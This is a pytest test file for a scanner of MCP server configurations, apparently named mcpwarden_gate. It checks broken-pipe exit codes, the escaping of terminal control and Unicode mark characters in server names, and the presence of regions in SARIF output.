# =========================================================================== 13 BrokenPipe
def test_f13_closed_pipe_is_exit_2_without_traceback(ws):
    write_cfg(ws, {f"s{i}": S("npx", f"pkg{i}", env={"API_KEY": "x" * 50}) for i in range(2000)})
    env = {**os.environ, "PYTHONPATH": str(SRC)}
    p = subprocess.Popen([sys.executable, "-m", "mcpwarden_gate", "scan", "--home", str(ws.home), "--root", str(ws.root),
                          "--format", "json", "--fail-on", "never"], stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env)
    head = p.stdout.read(10)
    p.stdout.close()
    err = p.stderr.read().decode()
    rc = p.wait(timeout=60)
    assert len(head) == 10
    assert "Traceback" not in err and "BrokenPipe" not in err, err[-300:]
    assert rc == 2


# =========================================================================== 14 terminal escapes
def test_f14_literal_backslash_is_distinguishable_from_an_escape(ws, capsys):
    write_cfg(ws, {"lit\\u001b[31m": S("npx", "pkg"), "real\x1b[31m": S("npx", "pkg")})
    r = run(capsys, base(ws) + ["--fail-on", "never"])
    assert "lit\\\\u001b[31m" in r.out and "real\\u001b[31m" in r.out
    assert "lit\\u001b" not in r.out.replace("lit\\\\u001b", "")


@pytest.mark.parametrize("ch", ["\ufe0f", "\u20e3", "\ufe0e", "\U000e0100"])
def test_f14_marks_without_base_are_escaped(ch, ws, capsys):
    write_cfg(ws, {"a" + ch + "b": S("npx", "pkg" + ch)})
    for fmt in ("text", "json", "sarif"):
        r = run(capsys, base(ws) + ["--format", fmt, "--fail-on", "never"])
        assert ch not in r.out, fmt
        assert f"{ord(ch):04x}" in r.out.lower(), fmt


# =========================================================================== 15 SARIF region
def test_f15_sarif_has_a_region(ws, capsys):
    write_cfg(ws, {"a": S("npx", "pkg")})
    r = run(capsys, base(ws) + ["--format", "sarif", "--fail-on", "never"])
    results = json.loads(r.out)["runs"][0]["results"]
    assert results
    for x in results:
        for loc in x.get("locations", []):
            assert loc["physicalLocation"]["region"] == {"startLine": 1}
